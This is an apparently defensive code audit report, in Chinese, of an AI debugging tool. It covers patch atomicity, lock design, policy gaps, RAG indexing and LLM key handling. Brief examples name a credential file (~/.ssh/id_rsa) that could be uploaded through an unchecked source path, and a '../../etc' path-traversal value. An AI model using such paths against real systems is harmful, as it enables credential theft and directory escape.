**关键问题**：如果一个 patch 包含多个文件，前几个文件已经成功 `write_text` 落盘，但后续文件的某个 hunk 失败，函数会 `return False`，但**已经写入的文件不会回滚**。`_apply_retry` 中的 `_restore_applied_backup` 依赖 `applied_patch.backup_manifest`，而 `text_patch.py` **不生成任何备份**——备份是由调用方（`apply_patch` 节点）生成的。如果 `apply_patch` 节点在调用 `apply_unified_diff` 之前生成了备份，那么备份覆盖的是**全部目标文件**，`_restore_applied_backup` 可以恢复；但如果 `apply_patch` 节点是“先 apply，成功后再记录 backup_manifest”，那么部分失败时 `applied_patch.ok` 为 False，`_restore_applied_backup` **不会执行**（因为 `if not ap.get("ok"): return`），工作区会停留在“部分文件已修改”的脏状态。

这与 `git apply` 的默认行为形成鲜明对比：`git apply` **默认是原子的**——如果任何 hunk 失败，整个 patch 不会被应用，工作区不被触碰。`text_patch.py` 缺少这个原子性保证。**结论 F（副作用幂等）的严重度因此升级**：不仅崩溃窗口存在，**部分失败窗口**也存在，而且 `text_patch.py` 本身不提供任何补偿机制。修复方向：要么在 `apply_unified_diff` 内部实现“先写临时文件，全部 hunk 成功后再原子替换”，要么在 `apply_patch` 节点中**在调用 `apply_unified_diff` 之前生成备份**（即使 apply 失败，备份也已存在，`_restore_applied_backup` 可以执行）。

### 新增 R4-1：`resolve_profile_path` 的线性扫描是 O(n) IO 风暴，项目增多后会拖慢每次 MCP 工具调用

`profile.py` 的 `resolve_profile_path`：

```python
for proj_dir in global_ws.iterdir():
    ...
    with open(prof_file, "r", encoding="utf-8") as f:
        data = yaml.safe_load(f) or {}
    root_str = data.get("project", {}).get("root", "")
    if Path(...).resolve() == cwd_path:
        return prof_file
```

每次调用 `rag_search_code`、`rag_search_datasheet`、`analyze_project` 等工具时，只要 CC 没有显式传 `profile`，都会触发这个线性扫描。每个项目目录的 `profile.yaml` 都需要**打开、读取、YAML 解析**，才能比较 `root`。如果有 50 个项目，每次调用就是 50 次文件 IO + YAML 解析。`mcp_server.py` 中的 `rag_search_code`、`rag_search_datasheet` 明确使用 `resolve_profile_path()` 自动发现，**没有缓存**。

**严重度：中。** 在单用户本地工具的场景下，50 个项目可能需要数秒，对于“简单编译报错”这种 Fast Track 场景，工具调用的固定开销已经侵蚀了 token 节省的收益。修复方向：在 `WORKSPACES_DIR` 下维护一个 `index.json`，记录 `{project_root_hash: profile_path}`，`resolve_profile_path` 先读索引（O(1)），索引未命中时才回退到线性扫描并更新索引。或者，在 `aiflow init .` 时将 `project.root` 的解析结果写入一个轻量元数据文件，避免每次解析 YAML。

### 新增 R4-2：`locks.py` 是 `not_implemented` 存根，但 `state.py` 已有真实锁实现——**两套锁系统并存**，架构分叉

`locks.py` 的 `acquire`/`release`/`heartbeat`/`list_locks` 全部返回 `make_not_implemented`，docstring 说“阶段 0 范围”。但 `state.py` 已经有完整的 `acquire_lock`/`release_lock`/`heartbeat`/`get_lock`，`runner.py` 使用的是 `state.acquire_lock`。`locks.py` 的 `release_all_for_task` 使用**裸 `sqlite3.connect`**，没有 WAL/busy_timeout，且**从未被调用**（grep 可见 `runner.cancel_task` 没有调用它）。

这意味着：
1. `locks.py` 是一个**死代码存根**，没有被任何生产路径引用；
2. 如果未来有人按 `locks.py` 的接口开发新节点，会发现它全部 `not_implemented`，然后**必须去读 `state.py` 才能找到真实实现**；
3. `release_all_for_task` 的裸连接是一个**隐藏的并发风险**——如果有人误用它，会在非 WAL 模式下打开 DB，与 `_connect` 的 WAL 连接产生锁冲突。

**严重度：中。** 这是架构分叉的典型信号：同一个概念（锁）有两个模块，一个存根、一个实现，docstring 的“阶段 0”标签已经过时。修复方向：要么删除 `locks.py`（让 `state.py` 成为唯一锁实现），要么把 `state.py` 的锁函数迁移到 `locks.py` 并让 `runner.py` 引用 `locks.py`，保持模块职责清晰。当前“两套并存”是最差的状态。

### 新增 R4-3：`policy.py` 的 `check_workspace` 只检查 `target_path`，不检查 `source_path`——`scp_put` 的本地源文件越界未被拦截

`check_workspace(target_path, workspace)` 只验证目标路径是否在 `write_paths` 内（或 `readonly_paths` 外）。`ActionContext` 有 `source_path` 字段，但 `check()` 函数中**从未对 `source_path` 调用 `check_workspace`**。`scp_put` 的语义是“把本地文件上传到远程”，`source_path` 是本地文件，`target_path` 是远程路径（通常由 `profile.deploy.target_dir` 约束）。如果 `source_path` 指向项目外的敏感文件（如 `~/.ssh/id_rsa`），`policy.py` 不会拦截，因为它只检查 `target_path`。

**严重度：中。** `README.md` §6.1 声明“`scp_put` 目标路径越出 `profile.deploy.target_dir` 永远 deny”，但没有声明“`scp_put` 的本地源文件必须在项目内”。如果 `scp_put` 工具函数本身没有额外检查（需后续审查 `tools/ssh.py`），那么存在**本地文件泄露**的风险。修复方向：在 `check()` 中对 `source_path` 也调用 `check_workspace`，或者在 `scp_put` 工具入口显式校验 `source_path` 在 `profile.root` 内。

### 新增 R4-4：`gate.py` 的 `validate_answer` 定义了 schema，但 `runner.submit_gate` **从未调用它**

`gate.py` 的 `validate_answer(gate_type, answer)` 返回 `(ok, errors)`，`_ALLOWED_VALUES` 和 `_REQUIRED_EXTRA_KEYS` 定义了 6 种 gate 的答案 schema。但 `runner.submit_gate` 的代码是：

```python
merged["gates"][gate_id] = answer
merged["_pending_gate"] = None
state.record_decision(...)
if answer.get("value") == "reject":
    ...
```

**没有调用 `validate_answer`**。这意味着 CC 或用户提交的 `answer` **完全不被校验**——`review_diff` 可以提交 `{"value": "foobar"}`，`push_approval` 可以缺少 `target_branch`，`gap_answer` 可以是空字符串。`validate_answer` 存在，但**没有接线**。

**严重度：中。** 这与 `CONVERSATION_RULES.md` R-Meta-3“基于证据，而非幻觉”的精神一致——gate 的答案 schema 是“证据契约”的一部分，不校验等于契约空转。修复方向：在 `submit_gate` 中调用 `validate_answer(pending.get("gate_type"), answer)`，如果失败则返回 `make_failure`，不修改任何状态。

### 新增 R4-5：`redact.py` 的脱敏规则扎实，但 `alias_map` 的 `description` 为空时渲染为裸别名，可能泄露原字符串的语义

`render_alias_map` 的逻辑是：

```python
for alias, desc in alias_map.items():
    lines.append(f"{alias} = {desc}" if desc else alias)
```

如果 `AliasRule.description` 为空，渲染结果是 `alias` 单独一行（没有 `= description`）。这本身不是安全问题，但如果 alias 本身是**用户自定义的短字符串**（如 `"DS"` 代表 `"DeepSeek"`），渲染为 `DS` 可能对 LLM 来说语义不明确，但至少不会泄露原字符串。**更值得关注的是**：`redact()` 先执行 `aliases`（用户配置的精确字符串替换），再执行内置密钥规则。如果用户的 alias 规则覆盖了一个密钥模式（例如把 `sk-xxxx` 映射为 `MyAPIKey`），那么内置的 `openai_key` 规则**不会再次匹配**（因为文本已经被替换为 `MyAPIKey`），`hits` 中只有 `alias:MyAPIKey`，**没有 `openai_key` 的命中标记**。这意味着**审计日志会遗漏“此处曾有一个 OpenAI key”的事实**——alias 替换“掩盖”了密钥的存在。

**严重度：中低。** 这不是功能 bug，而是**审计可见性**的缺口。修复方向：在 alias 替换后，对替换前的原始文本**单独执行一次内置规则扫描**（仅记录 `hits`，不再次替换），确保 `hits` 完整反映所有被脱敏的敏感信息类型。

### 新增 R4-6：`textio.py` 的编码回退顺序（UTF-8 → GBK → Latin-1）是合理的，但 GBK 解码“部分成功”的风险未被讨论

`read_text_fallback` 使用严格解码（`data.decode(enc)` 不带 `errors` 参数），UTF-8 失败后走 GBK。但 GBK 是一个**双字节编码**，且它的合法字节范围与 UTF-8 有重叠——一个 UTF-8 编码的中文文件如果被错误地按 GBK 解码，**可能“成功”解码出一串乱码中文**，而不是抛出 `UnicodeDecodeError`。这意味着 `read_text_fallback` 可能在 UTF-8 失败后、GBK “成功”但产出乱码，而**不会继续尝试 Latin-1**，因为 GBK 已经返回了结果。

**严重度：中低。** 对于 Keil 工程常见的 GBK 中文注释，UTF-8 解码会失败（因为 GBK 字节序列通常不是合法的 UTF-8），走 GBK 是正确的。但如果文件是 UTF-8 但包含一个非法字节，UTF-8 严格解码失败，GBK 可能“成功”产出乱码。修复方向：在 GBK 解码后检查**替换字符比例**或**常见中文标点是否存在**，如果质量过低，回退到 Latin-1 并标记 `encoding="latin-1"` 供调用方判断。当前实现“严格解码不吞坏字节”的设计哲学是正确的，但 GBK 的模糊性需要额外防护。

### 新增 R4-7：`paths.py` 的 `DATA_DIR` 默认在工具根目录下，但 `ensure_dirs()` **从未被自动调用**——首次运行的目录创建时机不确定

`paths.py` 定义了 `ensure_dirs()`，但**本批代码和之前轮次的代码中，没有看到任何地方在启动时调用 `ensure_dirs()`**。`init_db` 会 `p.parent.mkdir(parents=True, exist_ok=True)` 创建 DB 所在目录，但 `MODELS_DIR` 和 `WORKSPACES_DIR` 的创建依赖 `ensure_dirs()`。如果 `embedder.py` 或 `indexer.py` 在 `ensure_dirs()` 之前尝试写入 `MODELS_DIR`，会因目录不存在而失败（或者它们自己 mkdir，但代码不在本批中）。

**严重度：低。** 这是一个“等待被触发”的初始化顺序问题。修复方向：在 `cli.main()` 或 `mcp_server.run()` 的入口处调用 `paths.ensure_dirs()`，确保所有子目录在首次使用时已存在。

---

## 【最新结论】

### 结论 L（高）：`text_patch.py` 的补丁应用器**不具备部分失败原子性**，是结论 F（副作用幂等）的直接放大器

`apply_unified_diff` 逐文件写入，前序文件成功后如果后续文件失败，**不回滚已写入的文件**。`git apply` 默认是原子的（全部成功或全部不应用）。`text_patch.py` 缺少这个保证，使得“部分 patch 已应用”成为可能状态。`_apply_retry` 的 `_restore_applied_backup` 依赖 `applied_patch.ok`，如果 `apply_patch` 节点在部分失败时没有设置 `ok=True` 并记录 backup_manifest，回滚不会执行，工作区停留在脏状态。

**严重度：高。** 这是本轮最重要的发现。修复方向（任一）：
1. 在 `apply_unified_diff` 内部实现“先写临时文件，全部 hunk 成功后原子替换”（`os.replace`）；
2. 在 `apply_patch` 节点中**在调用 `apply_unified_diff` 之前生成备份**，并确保 `_restore_applied_backup` 在 `applied_patch.ok=False` 时也能被 `_apply_retry` 或崩溃恢复路径调用；
3. 如果 patch 来自 LLM，考虑在应用前用 `git apply --check` 做预验证（如果项目是 git），提前发现不可应用的 hunk。

### 结论 M（中）：`resolve_profile_path` 的线性扫描是 O(n) IO 风暴，与“Fast Track 低开销”的目标矛盾

每次自动发现 profile 都要遍历 `WORKSPACES_DIR` 下所有目录，打开、读取、YAML 解析每个 `profile.yaml`，比较 `root`。项目增多后，这个固定开销会侵蚀 Fast Track 的 token 节省收益。修复方向：维护 `WORKSPACES_DIR/index.json`，以 `cwd` 的 resolve 路径为 key，记录 profile 路径，O(1) 命中，未命中才回退扫描。

### 结论 N（中）：`locks.py` 与 `state.py` 两套锁系统并存，是架构分叉的典型信号

`locks.py` 全部 `not_implemented`，`state.py` 有真实实现，`runner.py` 用 `state.py`。`locks.py` 的 `release_all_for_task` 使用裸 `sqlite3.connect` 且从未被调用。这不是功能 bug，而是**模块职责不清**：同一概念有两个模块，存根模块的 docstring 已过时，未来贡献者会困惑。修复方向：删除 `locks.py`，或在 `locks.py` 中重新导出 `state` 的锁函数并标注“唯一真实实现在 state.py”，或者把锁实现迁移到 `locks.py` 并让 `state.py` 只负责任务/工件。

### 结论 O（中）：`policy.py` 的 `check_workspace` 只检查目标路径，`source_path` 越界未被拦截

`scp_put` 的本地源文件如果指向项目外的敏感文件，`policy.check()` 不会拦截。`README.md` 的安全模型只声明了目标路径的约束，没有声明源路径的约束。修复方向：在 `check()` 中对 `source_path` 也调用 `check_workspace`，或在 `scp_put` 工具入口显式校验。

### 结论 P（中）：`gate.py` 的 `validate_answer` 存在但 `runner.submit_gate` 从未调用，gate 答案 schema 是空转的

6 种 gate 的 answer schema 已定义，但 `submit_gate` 不校验。这意味着 `review_diff` 可以收到 `{"value": "foobar"}`，`push_approval` 可以缺少 `target_branch`。修复方向：在 `submit_gate` 中调用 `validate_answer`，失败则拒绝，不修改状态。

### 结论 Q（中低）：`redact.py` 的 alias 替换优先于内置密钥规则，可能“掩盖”密钥存在，导致审计日志遗漏

如果用户的 alias 规则覆盖了一个密钥模式，`hits` 中只有 `alias`，没有 `openai_key` 等标记。修复方向：在 alias 替换后，对原始文本单独扫描一次内置规则，仅记录 `hits`，确保审计完整性。

---

## 【外部参考】

**【外部参考 15｜安全策略的 Explicit Deny Wins 模型】**
runok 规则引擎采用 Explicit Deny Wins 模型（灵感来自 AWS IAM）：deny 永远覆盖 allow 和 ask，无论规则顺序如何；优先级为 deny(3) > ask(2) > pass(1) > allow(0)。[reference:4]aiflow 的 `policy.check()` 正是这个模型：硬编码底线（dangerous pattern、force push、protected branch）在 store 加载之前返回 deny，项目/全局规则无法覆盖。**这一层的设计是正确的，与行业最佳实践一致。** 建议在文档中显式声明“硬编码底线 = Explicit Deny”，以便贡献者理解为什么这些规则不能被配置覆盖。

**【外部参考 16｜`git apply` 的默认原子性与 `--reject` 的非原子降级】**
`git apply` 默认是原子的：如果部分 hunk 不适用，整个 patch 不会被应用，工作区不被触碰。`--reject` 选项将其降级为非原子模式，适用的 hunk 被应用，拒绝的 hunk 留在 `.rej` 文件中。**aiflow 的 `text_patch.py` 处于“隐式非原子”状态**：它没有 `git apply` 的原子保证，也没有 `.rej` 文件供人工修复。修复方向应参考 `git apply` 的原子性语义：要么全部成功，要么全部不应用（先写临时文件再原子替换），要么显式产出“部分应用”的报告并触发回滚/gate。

**【外部参考 17｜分布式锁的 fencing token 是正确性边界，租约 + 心跳只提供可用性】**
分布式锁的核心教训：**租约（lease）只解决“崩溃后锁自动释放”的可用性问题，不解决“旧持有者在租约过期后仍写入”的正确性问题**。fencing token（单调递增）在资源端拒绝旧 token 的写入，是唯一能防止“被暂停的旧持有者覆盖新持有者写操作”的机制。心跳必须与任务执行解耦（短租约 30s + 心跳 10s）。**aiflow 当前有 `lease_expires_at` 和 `heartbeat_at` 字段，但 `runner.py` 从未调用 `heartbeat()`，也没有 fencing token。** 这意味着锁的“正确性边界”不存在——即使租约未过期，也无法阻止一个“以为自己持锁但实际已过期”的进程继续写入。在单用户单机场景下，这或许可以接受，但结论 H（心跳缺位）的修复应**至少包含心跳线程**，fencing token 可作为未来多实例场景的储备。

**【外部参考 18｜SQLite 租约队列的 fencing 实现模式】**
heaven999b 的 SQLite 租约队列实现展示了正确的模式：`claim()` 用 `UPDATE ... WHERE status='queued'` 的 `rowcount` 判断是否抢占成功，`heartbeat()` 用 `UPDATE ... WHERE id=? AND fence=?` 校验 fencing token，失败时抛 `LeaseLostError`（而非返回 False，因为返回值容易被忽略）。心跳线程每隔 `lease/4` 续约，且**必须用自己的数据库连接**（SQLite 连接不能跨线程使用）。**与本项目比对**：aiflow 的 `acquire_lock` 使用 `BEGIN IMMEDIATE` + UPSERT 是正确的原子化，但 `runner.py` 缺少心跳线程和 fencing 校验。如果未来补心跳线程，必须注意 SQLite 连接不能跨线程共享，需要为心跳线程**新开连接**。

---

## 【本轮验证清单更新】

| 原编号 | 状态 | 本轮证据 |
|---|---|---|
| R2-2（--db 默认值） | **部分修正** | profile 无痕正确（工具侧 `data/`），但 DB 默认值 `.aiflow/` 仍在项目侧，两条路径独立 |
| R3-6（token_used 空壳） | 维持，本轮无新证据 | `ActionContext` 无 token 字段 |
| R3-1（回滚只覆盖 apply_patch） | **升级为结论 L** | `text_patch.py` 部分失败不回滚，使回滚问题更复杂 |
| R1-2（副作用幂等） | **升级** | `text_patch.py` 缺少 `git apply` 的原子性，部分失败窗口存在 |
| R1-3（heartbeat） | 维持结论 H | 外部参考 17/18 确认 fencing token + 心跳线程是正确模式 |
| R2-1（MCP 签名） | 本轮未触及 | — |
| R1-5（workspace hash） | **部分触及** | `resolve_profile_path` 用 `root` 匹配，没有 hash；记忆可携带性仍依赖路径 |
| **新增 R4-1** | **`resolve_profile_path` O(n) 线性扫描（中）** | `profile.py` `iterdir()` + 每个 YAML 解析 |
| **新增 R4-2** | **`locks.py` 与 `state.py` 两套锁系统并存（中）** | `locks.py` 全部 `not_implemented`，`state.py` 有真实实现 |
| **新增 R4-3** | **`check_workspace` 不检查 `source_path`（中）** | `policy.py` `check()` 只对 `target_path` 调用 |
| **新增 R4-4** | **`validate_answer` 未被 `submit_gate` 调用（中）** | `gate.py` 有 schema，`runner.submit_gate` 不校验 |
| **新增 R4-5** | **alias 替换掩盖密钥存在，审计 `hits` 不完整（中低）** | `redact.py` alias 优先于内置规则 |
| **新增 R4-6** | **GBK 部分成功风险（中低）** | `textio.py` GBK 可能“成功”产出乱码而不回退 Latin-1 |
| **新增 R4-7** | **`ensure_dirs()` 未被自动调用（低）** | `paths.py` 定义但入口未调用 |

> **下轮优先请求**：`aiflow/nodes/` 目录（`classify_symptom` 节点及其测试、`apply_patch` 节点、`verify` 节点）、`aiflow/tools/deploy.py`、`aiflow/tools/debug_jlink.py`、`aiflow/cognition/rag/` 下的 `embedder.py` 和 `indexer.py`（确认 `ensure_dirs()` 的调用时机与模型加载的冷启动路径）。


---

# Round 5｜审计批次：LLM接口、证据选择、认知检索与RAG管道（llm / evidence / analyze / retrieve / embedder / indexer / retriever）

## 【文件列表】
- `aiflow/core/llm.py`（DeepSeek 客户端、脱敏、JSON 解析、diff 提取、症状分类）
- `aiflow/core/evidence.py`（证据采集选择器，配置化词表兜底）
- `aiflow/cognition/analyze.py`（项目符号索引构建）
- `aiflow/cognition/retrieve.py`（符号优先 + 源码行兜底检索）
- `aiflow/cognition/rag/embedder.py`（bge-m3 加载与向量化）
- `aiflow/cognition/rag/indexer.py`（代码/PDF 索引构建）
- `aiflow/cognition/rag/retriever.py`（LanceDB 检索）

> 本轮聚焦 AI 认知与 RAG 数据管道。发现多处“设计意图与实现质量”的错位，其中 R5-2（embedder 无缓存）和 R5-4（分块策略与语义检索承诺矛盾）是直接影响核心体验的结构性缺陷。

---

## 【认知更新】

### 更新 R1-6（语义分类评估基准）：**证实**——`classify_symptom` 的实现只是“一次 LLM 调用 + JSON 解析”，没有任何评估、重试或兜底逻辑

`llm.classify_symptom` 的流程是：
```python
sys_prompt = load_skill_prompt("classify_symptom") or 兜底prompt
sys_prompt = sys_prompt.replace("{project_type}", project_type)
resp = client.chat.completions.create(..., response_format={"type":"json_object"}, temperature=0.1)
content = resp.choices[0].message.content or "{}"
# 手动剥离 markdown fence
data = json.loads(content)
tags = data.get("tags", [])
```

**关键缺口**：
1. **无重试**：`json.loads` 失败直接进 `except`，返回 `{"ok": False}`，没有“附带解析错误重试一次”的修复循环。业界标准做法（参考外部参考 19）是“validate, repair, retry”——首次失败时，将 `JSONDecodeError` 的文本附在重试 prompt 中，让模型修正。当前实现等于“模型一次不听话就彻底放弃”。
2. **无 schema 校验**：`tags` 被强转为 `list`（如果不是 list 则设为 `[]`），但**没有校验 tags 中的值是否在允许的枚举内**（`mcu_dead`、`linux_crash` 等）。模型可能返回 `["mcu_dead", "疑似电源问题"]`，后者会被下游 `evidence.select_evidence` 的 `tags` 集合忽略，但**不会触发任何警告**，用户和开发者都不知道模型输出了非法标签。
3. **`sys_prompt.replace("{project_type}", ...)` 的模板注入**：如果 `project_type` 包含 `{}` 或特殊字符，`replace` 是安全的（它是字面替换，不是 `.format()`），但 `skills/classify_symptom/prompt.md` **必须包含 `{project_type}` 占位符**，否则替换是 no-op，模型看不到项目类型。这个契约（prompt 文件必须包含特定占位符）没有被文档化或测试强制。
4. **`reasoning_effort="low"` 是一个非标准参数**：OpenAI Python SDK 的 `chat.completions.create` 不接受 `reasoning_effort`（这是 OpenAI 新 reasoning 模型的参数）。DeepSeek 的 OpenAI 兼容层是否支持这个参数？如果 DeepSeek 的 API 忽略未知参数，调用会静默成功但 `reasoning_effort` 无效；如果严格校验，会抛 `TypeError` 或 `BadRequest`。`analyze_crash_logs` 和 `generate_jlink_script` 也使用了这个参数。**这是一个未验证的兼容性假设**。

### 更新 R1-5（workspace hash 可携带性）：**部分修正**——`resolve_profile_path` 用 `root` 路径匹配，但 `indexer`/`retriever` 用 `prof.name` 作为 LanceDB 目录名，**项目重命名或同名项目冲突时会串数据**

`indexer.build_index` 中 `db_path = global_db_root / prof.name`，`retriever.search_code` 中 `db_path = global_db_root / prof.name`。`prof.name` 来自 `profile.yaml` 的 `project.name`，是**用户可任意设置的字符串**。如果两个不同的项目（不同路径）都叫 `dashboard`，它们的 RAG 索引会**写到同一个目录**，后索引的覆盖先索引的。这不是“记忆不可携带”，而是**记忆污染**——A 项目的代码索引可能被 B 项目的查询命中。

同时，`prof.name` 作为目录名**没有做路径安全校验**：如果用户把 `project.name` 设为 `../../etc` 或包含 `/`，`global_db_root / prof.name` 会逃逸出 `DATA_DIR`。虽然 profile 是用户自己写的，但无痕工具的安全边界应该在这里也成立。

### 更新 R3-6（token_used 数据管道断裂）：**本轮找到“数据源”**——`analyze_crash_logs` 返回 `tokens_used`，`propose_fix` 返回 `tokens_used`，`generate_jlink_script` 返回 `tokens_used`，但**这些值从未被传播到 `tasks.token_used`**

`llm.py` 中所有 LLM 调用都正确返回了 `tokens_used`（从 `resp.usage.total_tokens` 读取）。`summary.py` 的 `_state_summary_debug_crash` 也读取了 `analyze.get('tokens_used', 0)`。但**节点层（`nodes/`）没有把这些 `tokens_used` 通过 `update_task(..., token_used_delta=N)` 累加到数据库**。数据流在“LLM 函数返回 dict”和“节点写入 state”之间断裂。这是结论 G（token 预算刹车空壳）的**直接根因**：数据源存在，但聚合管道缺失。

### 新增 R5-1：`llm.py` 的 `_get_api_key` 会从 `~/.claude/settings.json` 和 `~/.claude.json` 中读取 `ANTHROPIC_AUTH_TOKEN` 作为 DeepSeek API Key——这是**语义混淆**，且存在误用风险

```python
for filename in [".claude/settings.json", ".claude.json"]:
    ...
    key = env_vars.get("ANTHROPIC_AUTH_TOKEN") or env_vars.get("DEEPSEEK_API_KEY")
```

`ANTHROPIC_AUTH_TOKEN` 是 Anthropic/Claude 的认证令牌，**不是 DeepSeek 的 API Key**。如果用户的 CC 配置中同时有 `ANTHROPIC_AUTH_TOKEN`（用于 Claude）和 `DEEPSEEK_API_KEY`（用于 DeepSeek），`or` 的短路逻辑会**优先返回 `ANTHROPIC_AUTH_TOKEN`**，然后用 Claude 的 token 去调用 DeepSeek API。DeepSeek 会拒绝这个无效 token，返回 401，`analyze_crash_logs` 的 `except Exception` 会捕获并返回 `ok=False`，但错误信息只是 `API call failed: 401 ...`，**用户和开发者都不会立刻意识到“用错了 token”**。

**严重度：中高。** 这不是一个“可能”的问题，而是一个**在同时使用 Claude 和 DeepSeek 的开发机上几乎必然触发**的配置冲突。修复方向：不要跨供应商复用 token。`ANTHROPIC_AUTH_TOKEN` 只用于 CC 的 Anthropic 调用，DeepSeek 调用只读 `DEEPSEEK_API_KEY`（环境变量或配置文件中的显式 DeepSeek 键）。如果确实要支持“从 CC 配置中读取”，必须**显式区分供应商**，不能 `or` 短路。

### 新增 R5-2：`embedder.get_model()` **每次调用都重新加载 SentenceTransformer**，在 daemon 场景下会反复加载 ~2GB 的 bge-m3 模型，导致内存雪崩

`embed_texts` 和 `embed_query`（虽然后者在本批代码中未定义，但 `retriever.py` 引用了它）都会调用 `get_model()`：
```python
def get_model() -> Any:
    ...
    return SentenceTransformer(str(local_model), device="cpu")
```

**没有任何进程内缓存**。`indexer.build_index` 在循环中调用 `embed_texts(batch)`，每次 `embed_texts` 都调用 `get_model()`，每次 `get_model()` 都**重新实例化** `SentenceTransformer`。虽然 `SentenceTransformer` 的构造可能内部有磁盘缓存（避免重复下载模型文件），但**模型权重会被重新加载到 RAM**。bge-m3 在 CPU 上约 **1–2 GB RAM**，反复加载/释放会导致：
1. 索引构建过程极其缓慢（每次 batch 都重新加载模型）；
2. 如果索引构建和 daemon 同时运行，内存峰值可能翻倍；
3. 如果 `get_model()` 的异常被捕获后重试（虽然当前没有显式重试），会反复进入“下载/加载”路径。

**严重度：高。** 这是本轮最重要的性能缺陷。业界标准做法是模块级单例缓存（`_MODEL_CACHE = None`，首次加载后复用）或 `functools.lru_cache`。`SentenceTransformer` 的加载成本是**秒级**（甚至十秒级，取决于磁盘和 CPU），在循环中反复调用是不可接受的。

### 新增 R5-3：`retrieve.py` 的 RAG fallback 被 `except Exception: pass` 包裹——**RAG 检索的任何失败都被静默吞掉**，用户和开发者完全看不到

```python
if not result:
    try:
        from aiflow.cognition.rag.retriever import search_code
        rag_r = search_code(profile_path, query, top_k=top_k)
        ...
    except Exception:
        pass
```

`search_code` 内部已经返回 `ToolResult`（`ok=False` 时携带 `errors`），但 `retrieve_context` **完全忽略 `rag_r.ok` 和 `rag_r.errors`**，只在 `rag_r.ok` 为 True 时读取 `results`。如果 `search_code` 抛异常（如 `import lancedb` 失败、模型加载失败、DB 文件损坏），`except Exception: pass` 会静默吞掉，然后 `retrieve_context` 继续执行“最终判定”，如果 `project.yaml` 存在，会返回一个**空 results 的成功响应**——CC 看到 `ok=True, count=0`，以为“检索成功但没有相关内容”，而实际上 **RAG 层完全崩溃了**。

**严重度：高。** 这是结论 K（工具错误信息可恢复性）的又一实例。`except Exception: pass` 在认知层的核心 fallback 链路上，意味着“语义检索兜底”这个 aiflow 的差异化能力可以**静默失效**而无人知晓。修复方向：至少把 `rag_r.errors` 和异常信息附加到 `retrieve_context` 的 `warnings` 或 `data["rag_fallback_error"]` 中，让 CC 和用户看到“RAG 未参与”的事实。

### 新增 R5-4：`indexer._chunk_code_file` 按 **固定 50 行** 切分代码，与 `ARCHITECTURE.md` 承诺的“Graph RAG / Tree-sitter 语义检索”严重脱节

```python
def _chunk_code_file(path: Path) -> list[str]:
    """极简代码分块：目前按 50 行切分，后续可替换为 Tree-sitter。"""
    ...
    for i in range(0, len(lines), chunk_size):
        chunk = "\n".join(lines[i:i+chunk_size])
```

固定 50 行切分是 RAG 质量最低的策略：函数与类会被**拦腰截断**，跨文件调用关系完全丢失，嵌入向量捕获的是“50 行连续文本”而非“语义单元”。`pyproject.toml` 的 `rag` optional dependency 中已经包含 `tree-sitter>=0.25` 和 `tree-sitter-language-pack>=0.1`，**依赖已声明但未使用**——这是“承诺了语义检索，交付了固定窗口”的典型信号。

`ARCHITECTURE.md` §1.2 明确承诺“Graph RAG：引入 Tree-sitter 提取跨文件/多线程调用关系”，但当前 `indexer.py` 的 docstring 承认“后续可替换为 Tree-sitter”。外部参考 4 的实证数据：AST-based chunking 在答案正确性上 **70% vs 59–61%**（固定窗口），且“Tree-sitter never lets the chunker break the unit the query is asking for”。对于嵌入式调试场景（“这个中断处理函数在哪里”、“这个寄存器操作是否在锁内”），固定 50 行分块会**严重降低检索命中率**。

**严重度：高（对核心承诺的偏离）。** 这不是“可以推迟的优化”，因为 RAG 检索质量直接决定了 `retrieve_context` 能否给 `propose_fix` 提供正确的代码上下文，进而决定了 patch 的正确性。建议至少在 `_iter_source_files` 中过滤掉 `pytest` 测试文件或 `third_party`，并对 C/C++ 文件尝试用简单的“函数边界”启发式分块（按 `{...}` 大括号匹配），作为 tree-sitter 的过渡方案。

### 新增 R5-5：LanceDB 的 **`drop_table` + `create_table` 是“全量重建”**，每次 `rag index` 都会删除整个索引并重建——与“增量索引”的承诺矛盾，且存在并发崩溃时的数据丢失风险

`indexer.build_index`：
```python
if _TABLE_NAME in db.table_names():
    db.drop_table(_TABLE_NAME)
table = db.create_table(_TABLE_NAME, data=all_chunks)
```

这不是增量更新，而是**全量覆盖**。每次用户运行 `aiflow rag index`，即使只改了一个文件，整个索引也会被删除并重建。外部参考 6 明确指出 LanceDB 支持 `optimize()` 进行增量索引更新，且“Add a id string column as primary key for upsert and delete operations”。当前实现完全绕过了 LanceDB 的增量能力。

**更严重的是一致性风险**：`drop_table` 和 `create_table` 之间如果进程崩溃（或磁盘满、或 `create_table` 失败），**索引会处于“表已删除、新表未建”的空状态**。下一次 `rag search` 会报 “Table not found”，用户必须重新运行 `rag index`。外部参考 7 指出 LanceDB 使用**排他性文件锁**（“only one process can access the database at a time”），如果 daemon 或另一个索引进程正在写，`drop_table` 会因锁冲突而失败或挂起。当前代码没有处理这个失败模式。

**严重度：中高。** 修复方向：使用 LanceDB 的 `merge_insert`（upsert）或 `optimize()` 替代 `drop_table+create_table`；如果必须全量重建，先写到一个临时表名，成功后再原子重命名（或 LanceDB 的 `replace` 语义），确保“重建失败时旧索引仍可用”。

### 新增 R5-6：`evidence.select_evidence` 的设计是正确的（LLM 标签优先，词表兜底），但 `tags` 的**语义标签与词表类别名称存在耦合风险**

`check(cond_tag, cond_kw)` 的逻辑：
```python
def check(cond_tag, cond_kw):
    if tags:
        return cond_tag in tags
    return _hit(sym, cond_kw)
```

当 `tags` 非空时，**完全忽略词表**，只依赖 LLM 标签。这意味着如果 `classify_symptom` 返回了一个**不完整的标签集**（例如用户说“MCU 死机，串口也连不上”，模型只返回 `["mcu_dead"]`，遗漏了 `comm_failure`），`select_evidence` 不会再用词表兜底补全。`tags` 非空 = “LLM 说了算，词表闭嘴”。这是一个**二元信任切换**，而不是“LLM 优先、词表补充”的融合策略。

更微妙的是：`classify_symptom` 的兜底 prompt 列出了 `mcu_dead, linux_crash, linux_hang, comm_failure, fast_track, physical, unknown`，而 `evidence.py` 中 `check` 调用的 `cond_tag` 是 `fast_track`、`mcu_dead`、`linux_crash`、`linux_hang`、`physical`——**这些字符串是硬编码在 `evidence.py` 中的**，与 `classify_symptom` 的 prompt 枚举**没有契约绑定**。如果 `skills/classify_symptom/prompt.md` 中的标签名改了（例如把 `mcu_dead` 改成 `mcu_hang`），`evidence.py` 的 `check("mcu_dead", ...)` 会**静默失效**，因为 tags 中没有 `mcu_dead`，而词表兜底又因为 `tags` 非空而被跳过。

**严重度：中。** 修复方向：在 `classify_symptom` 的输出上做 schema 校验，强制 `tags` 是允许枚举的子集；或者让 `evidence.select_evidence` 使用“LLM 标签 ∪ 词表命中”的并集，而不是二元切换。

